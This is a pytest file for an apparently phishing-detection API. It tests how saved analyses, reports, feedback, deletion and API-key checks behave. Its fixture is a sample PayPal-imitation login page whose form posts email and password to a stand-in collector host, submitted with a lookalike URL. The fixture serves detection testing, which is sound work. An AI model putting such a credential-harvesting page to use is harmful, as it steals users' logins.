import json

from app.main import app
from fastapi.testclient import TestClient

client = TestClient(app)

PHISH_HTML = """<html><head><title>PayPal - Log in</title></head><body><h1>PayPal</h1>
<p>Sign in to your account</p>
<form action="http://collector-evil.net/post.php" method="post">
<input type="text" name="email"><input type="password" name="password">
<button>Log in</button></form></body></html>"""
UNKNOWN_ID = "0" * 32


def analyse(monkeypatch, tmp_path, save="true", url="http://paypa1-secure.xyz/login?token=SECRET123"):
    monkeypatch.setenv("PHISHGUARD_URL_MODEL_DIR", str(tmp_path))
    monkeypatch.setenv("PHISHGUARD_EMAIL_MODEL_DIR", str(tmp_path))
    return client.post("/api/v1/analyze/multimodal",
                       data={"url": url, "html": PHISH_HTML, "save": save})


def test_saved_analysis_can_be_listed_and_opened(monkeypatch, tmp_path):
    r = analyse(monkeypatch, tmp_path)
    assert r.status_code == 200 and r.json()["saved"] is True
    aid = r.json()["analysis_id"]
    detail = client.get(f"/api/v1/analyses/{aid}")
    assert detail.status_code == 200
    assert detail.json()["fusion"]["risk_category"] == r.json()["fusion"]["risk_category"]
    listing = client.get("/api/v1/analyses?limit=100").json()
    assert any(i["analysis_id"] == aid for i in listing["items"])
    assert listing["total"] >= 1


def test_query_string_is_not_stored(monkeypatch, tmp_path):
    aid = analyse(monkeypatch, tmp_path).json()["analysis_id"]
    stored = client.get(f"/api/v1/analyses/{aid}").text
    assert "SECRET123" not in stored
    item = next(i for i in client.get("/api/v1/analyses?limit=100").json()["items"]
                if i["analysis_id"] == aid)
    assert item["url_host"] == "paypa1-secure.xyz"
    assert set(item["inputs_provided"]) == {"url", "credential"}


def test_not_saved_when_user_opts_out(monkeypatch, tmp_path):
    r = analyse(monkeypatch, tmp_path, save="false")
    assert r.json()["saved"] is False
    assert client.get(f"/api/v1/analyses/{r.json()['analysis_id']}").status_code == 404


def test_report_download(monkeypatch, tmp_path):
    aid = analyse(monkeypatch, tmp_path).json()["analysis_id"]
    r = client.get(f"/api/v1/analyses/{aid}/report")
    assert r.status_code == 200
    assert "attachment" in r.headers["content-disposition"]
    body = json.loads(r.text)
    assert body["format"] == "phishguard-report-v1" and body["report"]["analysis_id"] == aid


def test_delete_removes_analysis_and_feedback(monkeypatch, tmp_path):
    aid = analyse(monkeypatch, tmp_path).json()["analysis_id"]
    assert client.post("/api/v1/feedback", json={"analysis_id": aid, "rating": "correct"}).status_code == 200
    assert client.delete(f"/api/v1/analyses/{aid}").json() == {"deleted": True}
    assert client.get(f"/api/v1/analyses/{aid}").status_code == 404
    assert client.delete(f"/api/v1/analyses/{aid}").status_code == 404


def test_feedback_validation(monkeypatch, tmp_path):
    aid = analyse(monkeypatch, tmp_path).json()["analysis_id"]
    assert client.post("/api/v1/feedback", json={"analysis_id": aid, "rating": "great"}).status_code == 422
    assert client.post("/api/v1/feedback",
                       json={"analysis_id": aid, "rating": "unsure", "comment": "x" * 501}).status_code == 422
    assert client.post("/api/v1/feedback",
                       json={"analysis_id": UNKNOWN_ID, "rating": "unsure"}).status_code == 404


def test_bad_ids_are_rejected():
    assert client.get("/api/v1/analyses/not-a-valid-id").status_code == 422
    assert client.get(f"/api/v1/analyses/{UNKNOWN_ID}").status_code == 404


def test_stats_count_saved_analyses(monkeypatch, tmp_path):
    before = client.get("/api/v1/analyses/stats").json()["total"]
    analyse(monkeypatch, tmp_path)
    after = client.get("/api/v1/analyses/stats").json()
    assert after["total"] == before + 1
    assert sum(after["by_category"].values()) == after["total"]


def test_api_key_protects_history_when_enabled(monkeypatch):
    monkeypatch.setenv("PHISHGUARD_API_KEY", "test-key-123")
    assert client.get("/api/v1/analyses").status_code == 401
    assert client.get("/api/v1/analyses", headers={"X-API-Key": "wrong"}).status_code == 401
    assert client.get("/api/v1/analyses", headers={"X-API-Key": "test-key-123"}).status_code == 200
    assert client.get("/api/v1/health").status_code == 200  # health stays open